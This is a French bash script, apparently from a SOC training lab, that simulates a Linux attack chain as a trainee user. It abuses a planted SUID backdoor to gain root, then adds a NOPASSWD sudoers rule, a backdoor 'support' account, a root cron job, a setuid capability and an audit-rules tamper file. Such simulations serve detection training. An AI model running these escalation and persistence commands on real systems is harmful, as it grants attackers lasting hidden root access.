#!/bin/bash
# 04-simuler-attaques.sh — chaîne d'élévation de privilèges et de persistance simulée.
# Exécuté depuis l'hôte via SSH en tant que stagiaire (auid/loginuid = 1001).
set -uo pipefail

echo "== Simulation d'une chaîne d'élévation et de persistance · $(date -Is) =="
echo "  sujet    : $(id)"
echo "  loginuid : $(cat /proc/self/loginuid)"
echo "  hôte     : $(hostname) · $(uname -sr)"
echo

echo "-- 1. Tentative sudo directe (doit être refusée) --"
sudo -n id 2>&1 | sed 's/^/   /'
echo "   code retour = ${PIPESTATUS[0]}"
echo

echo "-- 2. Exécution du binaire SUID /opt/soc-tools/suid-backdoor --"
echo "   binaire : $(stat -c '%A %U:%G %n' /opt/soc-tools/suid-backdoor)"
/opt/soc-tools/suid-backdoor -p -c 'id; echo "euid=$(id -u)"' 2>&1 | sed 's/^/   /'
echo

echo "-- 3. Persistance et actions post-exploitation depuis le shell euid=0 --"
/opt/soc-tools/suid-backdoor -p -c '
set -x
echo "support ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/90-support
chmod 440 /etc/sudoers.d/90-support
visudo -cf /etc/sudoers
useradd -m -s /bin/bash support 2>&1 || true
tail -1 /etc/passwd
echo "# maj soc" > /etc/cron.d/soc-update
echo "* * * * * root id > /tmp/soc-cron-run.txt" >> /etc/cron.d/soc-update
chmod 644 /etc/cron.d/soc-update
python3 -c "import os; os.setuid(0); print(\"setuid -> uid\", os.getuid(), \"euid\", os.geteuid())"
cp /usr/bin/id /opt/soc-tools/cap-id
setcap cap_setuid+ep /opt/soc-tools/cap-id
getcap /opt/soc-tools/cap-id
printf "not-a-module" > /tmp/evil.ko
insmod /tmp/evil.ko 2>&1 || true
echo "# tentative de desactivation" > /etc/audit/rules.d/99-tamper.rules
setpriv --inh-caps=-all --bounding-set=-all /usr/bin/id 2>&1 || true
set +x
' 2>&1 | sed 's/^/   /'
echo

echo "-- 4. Vérification de la persistance laissée sur la VM --"
echo "   sudoers : $(cat /etc/sudoers.d/90-support)"
echo "   compte  : $(id support)"
echo "   cron    : $(tr '\n' ' ' < /etc/cron.d/soc-update)"
echo "   tamper  : $(/opt/soc-tools/suid-backdoor -p -c "stat -c '%A %U:%G %n' /etc/audit/rules.d/99-tamper.rules")"
echo "   cap-id  : $(getcap /opt/soc-tools/cap-id)"
echo

echo "-- 5. Contrôle : support obtient root via la règle sudoers déposée --"
/opt/soc-tools/suid-backdoor -p -c 'setpriv --reuid=0 --regid=0 --clear-groups runuser -u support -- sudo -n id' 2>&1 | sed 's/^/   /'
echo

echo "== Fin de la simulation · $(date -Is) =="
